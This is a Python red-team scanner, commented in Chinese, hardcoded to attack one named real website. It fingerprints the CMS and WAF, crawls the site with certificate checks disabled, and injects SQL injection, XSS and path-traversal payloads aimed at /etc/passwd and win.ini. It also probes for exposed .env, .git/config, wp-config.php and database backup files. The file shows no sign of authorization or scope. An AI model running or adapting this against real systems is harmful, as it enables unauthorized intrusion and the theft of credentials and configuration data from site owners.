"""
红队渗透测试 - 51cg1.com
深度扫描和漏洞利用
"""

import asyncio
import aiohttp
import re
import ssl
from urllib.parse import urljoin, urlparse, parse_qs
from bs4 import BeautifulSoup
from typing import List, Dict, Set

class RedTeamScanner:
    def __init__(self, target: str):
        self.target = target
        self.visited_urls: Set[str] = set()
        self.vulnerabilities: List[Dict] = []
        self.crawled_pages: List[Dict] = []
        # 禁用SSL验证
        self.ssl_context = ssl.create_default_context()
        self.ssl_context.check_hostname = False
        self.ssl_context.verify_mode = ssl.CERT_NONE
        
    async def scan(self):
        """执行完整的红队扫描"""
        print(f"🎯 开始红队扫描: {self.target}")
        print("=" * 80)
        
        # 1. 信息收集
        await self.info_gathering()
        
        # 2. 爬取网站
        await self.crawl_website()
        
        # 3. 漏洞扫描
        await self.vulnerability_scan()
        
        # 4. 生成报告
        self.generate_report()
        
    async def info_gathering(self):
        """信息收集阶段"""
        print("\n[阶段1] 信息收集")
        print("-" * 80)
        
        try:
            connector = aiohttp.TCPConnector(ssl=self.ssl_context)
            async with aiohttp.ClientSession(connector=connector) as session:
                async with session.get(self.target, timeout=aiohttp.ClientTimeout(total=10)) as response:
                    headers = dict(response.headers)
                    html = await response.text()
                    
                    print(f"✓ 状态码: {response.status}")
                    print(f"✓ Server: {headers.get('Server', 'Unknown')}")
                    print(f"✓ X-Powered-By: {headers.get('X-Powered-By', 'Unknown')}")
                    print(f"✓ Content-Type: {headers.get('Content-Type', 'Unknown')}")
                    
                    # 检测CMS
                    cms = self.detect_cms(html, headers)
                    if cms:
                        print(f"✓ 检测到CMS: {cms}")
                    
                    # 检测WAF
                    waf = self.detect_waf(headers)
                    if waf:
                        print(f"⚠️  检测到WAF: {waf}")
                    
        except Exception as e:
            print(f"✗ 信息收集失败: {e}")
    
    def detect_cms(self, html: str, headers: Dict) -> str:
        """检测CMS类型"""
        cms_patterns = {
            'WordPress': [r'wp-content', r'wp-includes', r'/wp-json/'],
            'Typecho': [r'Typecho', r'/usr/themes/', r'/var/'],
            'Emlog': [r'emlog', r'/content/templates/'],
            'Z-Blog': [r'zblog', r'zb_system'],
            'Hexo': [r'hexo', r'generator.*hexo'],
            'Hugo': [r'hugo', r'generator.*hugo'],
        }
        
        for cms, patterns in cms_patterns.items():
            for pattern in patterns:
                if re.search(pattern, html, re.I):
                    return cms
        return None
    
    def detect_waf(self, headers: Dict) -> str:
        """检测WAF"""
        waf_headers = {
            'cloudflare': 'cf-ray',
            'akamai': 'akamai',
            'aliyun': 'ali',
            'tencent': 'tencent',
        }
        
        for waf, header_key in waf_headers.items():
            for key in headers.keys():
                if header_key in key.lower():
                    return waf
        return None
    
    async def crawl_website(self):
        """爬取网站"""
        print("\n[阶段2] 网站爬取")
        print("-" * 80)
        
        to_visit = [self.target]
        max_pages = 50  # 限制爬取页面数
        
        connector = aiohttp.TCPConnector(ssl=self.ssl_context)
        async with aiohttp.ClientSession(connector=connector) as session:
            while to_visit and len(self.visited_urls) < max_pages:
                url = to_visit.pop(0)
                
                if url in self.visited_urls:
                    continue
                
                try:
                    async with session.get(url, timeout=aiohttp.ClientTimeout(total=10)) as response:
                        if response.status == 200:
                            html = await response.text()
                            self.visited_urls.add(url)
                            
                            # 提取链接
                            soup = BeautifulSoup(html, 'html.parser')
                            for link in soup.find_all('a', href=True):
                                href = link['href']
                                full_url = urljoin(url, href)
                                
                                # 只爬取同域名
                                if urlparse(full_url).netloc == urlparse(self.target).netloc:
                                    if full_url not in self.visited_urls and full_url not in to_visit:
                                        to_visit.append(full_url)
                            
                            # 保存页面信息
                            self.crawled_pages.append({
                                'url': url,
                                'html': html,
                                'headers': dict(response.headers)
                            })
                            
                            print(f"✓ 爬取: {url}")
                            
                except Exception as e:
                    print(f"✗ 爬取失败 {url}: {e}")
                
                await asyncio.sleep(0.5)  # 避免过快请求
        
        print(f"\n✓ 共爬取 {len(self.crawled_pages)} 个页面")
    
    async def vulnerability_scan(self):
        """漏洞扫描"""
        print("\n[阶段3] 漏洞扫描")
        print("-" * 80)
        
        for page in self.crawled_pages:
            url = page['url']
            html = page['html']
            headers = page['headers']
            
            # SQL注入检测
            await self.test_sql_injection(url)
            
            # XSS检测
            await self.test_xss(url)
            
            # 路径遍历检测
            await self.test_path_traversal(url)
            
            # 敏感文件检测
            await self.test_sensitive_files(url)
            
            # 安全头检测
            self.test_security_headers(url, headers)
    
    async def test_sql_injection(self, url: str):
        """测试SQL注入"""
        parsed = urlparse(url)
        if not parsed.query:
            return
        
        params = parse_qs(parsed.query)
        
        # SQL注入payload
        payloads = [
            "' OR '1'='1",
            "' OR 1=1--",
            "\" OR \"1\"=\"1",
            "' UNION SELECT NULL--",
            "1' AND 1=1--",
            "1 OR 1=1",
        ]
        
        async with aiohttp.ClientSession() as session:
            for param_name in params.keys():
                for payload in payloads:
                    test_url = url.replace(f"{param_name}={params[param_name][0]}", 
                                          f"{param_name}={payload}")
                    
                    try:
                        async with session.get(test_url, timeout=aiohttp.ClientTimeout(total=5)) as response:
                            text = await response.text()
                            
                            # 检测SQL错误
                            sql_errors = [
                                r'SQL syntax',
                                r'mysql_fetch',
                                r'Warning.*mysql',
                                r'PostgreSQL.*ERROR',
                                r'SQLite.*error',
                                r'ORA-\d{5}',
                            ]
                            
                            for error_pattern in sql_errors:
                                if re.search(error_pattern, text, re.I):
                                    self.vulnerabilities.append({
                                        'type': 'SQL注入',
                                        'severity': 'HIGH',
                                        'url': url,
                                        'param': param_name,
                                        'payload': payload,
                                        'evidence': re.search(error_pattern, text, re.I).group(0)
                                    })
                                    print(f"🔥 发现SQL注入: {url} (参数: {param_name})")
                                    return
                    except:
                        pass
    
    async def test_xss(self, url: str):
        """测试XSS"""
        parsed = urlparse(url)
        if not parsed.query:
            return
        
        params = parse_qs(parsed.query)
        
        # XSS payload
        payloads = [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
        ]
        
        async with aiohttp.ClientSession() as session:
            for param_name in params.keys():
                for payload in payloads:
                    test_url = url.replace(f"{param_name}={params[param_name][0]}", 
                                          f"{param_name}={payload}")
                    
                    try:
                        async with session.get(test_url, timeout=aiohttp.ClientTimeout(total=5)) as response:
                            text = await response.text()
                            
                            # 检测payload是否被反射
                            if payload in text:
                                self.vulnerabilities.append({
                                    'type': 'XSS',
                                    'severity': 'MEDIUM',
                                    'url': url,
                                    'param': param_name,
                                    'payload': payload
                                })
                                print(f"🔥 发现XSS: {url} (参数: {param_name})")
                                return
                    except:
                        pass
    
    async def test_path_traversal(self, url: str):
        """测试路径遍历"""
        parsed = urlparse(url)
        if not parsed.query:
            return
        
        params = parse_qs(parsed.query)
        
        # 路径遍历payload
        payloads = [
            "../../../../etc/passwd",
            "..\\..\\..\\..\\windows\\win.ini",
            "....//....//....//etc/passwd",
        ]
        
        async with aiohttp.ClientSession() as session:
            for param_name in params.keys():
                # 只测试看起来像文件参数的
                if any(kw in param_name.lower() for kw in ['file', 'path', 'page', 'include']):
                    for payload in payloads:
                        test_url = url.replace(f"{param_name}={params[param_name][0]}", 
                                              f"{param_name}={payload}")
                        
                        try:
                            async with session.get(test_url, timeout=aiohttp.ClientTimeout(total=5)) as response:
                                text = await response.text()
                                
                                # 检测文件内容
                                if 'root:' in text or '[extensions]' in text:
                                    self.vulnerabilities.append({
                                        'type': '路径遍历',
                                        'severity': 'HIGH',
                                        'url': url,
                                        'param': param_name,
                                        'payload': payload
                                    })
                                    print(f"🔥 发现路径遍历: {url} (参数: {param_name})")
                                    return
                        except:
                            pass
    
    async def test_sensitive_files(self, base_url: str):
        """测试敏感文件"""
        sensitive_paths = [
            '/.git/config',
            '/.env',
            '/phpinfo.php',
            '/info.php',
            '/admin/',
            '/phpmyadmin/',
            '/backup.sql',
            '/database.sql',
            '/config.php',
            '/wp-config.php',
        ]
        
        async with aiohttp.ClientSession() as session:
            for path in sensitive_paths:
                test_url = urljoin(base_url, path)
                
                try:
                    async with session.get(test_url, timeout=aiohttp.ClientTimeout(total=5)) as response:
                        if response.status == 200:
                            self.vulnerabilities.append({
                                'type': '敏感文件泄露',
                                'severity': 'HIGH',
                                'url': test_url,
                                'status': response.status
                            })
                            print(f"🔥 发现敏感文件: {test_url}")
                except:
                    pass
    
    def test_security_headers(self, url: str, headers: Dict):
        """测试安全响应头"""
        missing_headers = []
        
        if 'X-Frame-Options' not in headers:
            missing_headers.append('X-Frame-Options')
        
        if 'Content-Security-Policy' not in headers:
            missing_headers.append('Content-Security-Policy')
        
        if 'X-Content-Type-Options' not in headers:
            missing_headers.append('X-Content-Type-Options')
        
        if missing_headers:
            self.vulnerabilities.append({
                'type': '安全头缺失',
                'severity': 'LOW',
                'url': url,
                'missing': missing_headers
            })
    
    def generate_report(self):
        """生成报告"""
        print("\n" + "=" * 80)
        print("📊 扫描报告")
        print("=" * 80)
        
        print(f"\n目标: {self.target}")
        print(f"爬取页面: {len(self.crawled_pages)}")
        print(f"发现漏洞: {len(self.vulnerabilities)}")
        
        if self.vulnerabilities:
            print("\n🔥 漏洞详情:")
            print("-" * 80)
            
            # 按严重程度分组
            high = [v for v in self.vulnerabilities if v.get('severity') == 'HIGH']
            medium = [v for v in self.vulnerabilities if v.get('severity') == 'MEDIUM']
            low = [v for v in self.vulnerabilities if v.get('severity') == 'LOW']
            
            if high:
                print(f"\n[HIGH] 高危漏洞 ({len(high)}个):")
                for v in high:
                    print(f"  • {v['type']}: {v['url']}")
                    if 'param' in v:
                        print(f"    参数: {v['param']}")
                    if 'payload' in v:
                        print(f"    Payload: {v['payload']}")
                    if 'evidence' in v:
                        print(f"    证据: {v['evidence'][:100]}")
            
            if medium:
                print(f"\n[MEDIUM] 中危漏洞 ({len(medium)}个):")
                for v in medium:
                    print(f"  • {v['type']}: {v['url']}")
            
            if low:
                print(f"\n[LOW] 低危漏洞 ({len(low)}个):")
                for v in low:
                    print(f"  • {v['type']}: {v['url']}")
        else:
            print("\n✓ 未发现明显漏洞")
        
        print("\n" + "=" * 80)


async def main():
    scanner = RedTeamScanner("https://51cg1.com")
    await scanner.scan()


if __name__ == "__main__":
    asyncio.run(main())
